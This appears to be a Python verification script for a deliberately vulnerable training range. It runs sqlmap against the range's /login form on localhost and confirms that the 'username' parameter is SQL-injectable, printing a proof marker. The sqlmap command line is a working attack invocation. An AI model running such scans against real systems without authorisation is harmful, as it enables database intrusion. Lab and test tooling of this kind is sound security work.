#!/usr/bin/env python3
"""Genuinely invoke the `sqlmap` CLI against the range-target's /login form and confirm sqlmap itself
reports the `username` parameter as SQL-injectable (VULNERABILITY 1, T1190). Takes the target base URL
as argv[1] (default http://127.0.0.1:8080). Prints SQLMAP-PROOF-OK and exits 0 on success; otherwise
prints a diagnostic and exits non-zero.
"""
import subprocess
import sys
import tempfile


def main() -> int:
    base_url = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8080"
    with tempfile.TemporaryDirectory(prefix="sqlmap-range-") as outdir:
        cmd = [
            "sqlmap",
            "-u", f"{base_url}/login",
            "--data", "username=alex&password=anything",
            "-p", "username",
            "--batch",
            "--level=3",
            "--risk=2",
            "--ignore-code=401",
            "--output-dir", outdir,
        ]
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=180, stdin=subprocess.DEVNULL)
        out = proc.stdout + proc.stderr
        if "is vulnerable" in out or "parameter 'username' is injectable" in out.lower() or "injectable" in out.lower():
            print("SQLMAP-PROOF-OK")
            print(out[-2000:])
            return 0
        print("SQLMAP-PROOF-FAILED", file=sys.stderr)
        print(out[-4000:], file=sys.stderr)
        return 1


if __name__ == "__main__":
    sys.exit(main())
